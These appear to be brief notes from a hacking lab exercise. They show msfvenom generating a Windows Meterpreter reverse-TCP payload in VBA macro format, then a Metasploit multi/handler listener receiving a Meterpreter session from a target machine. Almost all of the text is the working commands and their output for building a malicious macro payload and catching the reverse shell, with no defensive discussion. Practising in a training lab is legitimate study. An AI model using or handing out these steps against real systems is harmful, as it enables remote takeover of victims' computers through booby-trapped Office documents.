  

Creating a payload

```Plain
user@AttackBox$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.50.159.15 LPORT=443 -f vba[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 341 bytes
Final size of vba file: 2698 bytes
```

  

Getting reverse shell

```Plain
user@AttackBox$ msfconsole -qmsf5 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf5 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
msf5 exploit(multi/handler) > set LHOST 10.50.159.15
LHOST => 10.50.159.15
msf5 exploit(multi/handler) > set LPORT 443
LPORT => 443
msf5 exploit(multi/handler) > exploit

[*] Started reverse TCP handler on 10.50.159.15:443
```

  

Interacting with reverseshell

msf5 exploit(multi/handler) > exploit

[_] Started reverse TCP handler on 10.50.159.15:443  
[  
_] Sending stage (176195 bytes) to 10.10.215.43  
[*] Meterpreter session 1 opened (10.50.159.15:443 -> 10.10.215.43:50209) at 2021-12-13 10:46:05 +0000  
meterpreter >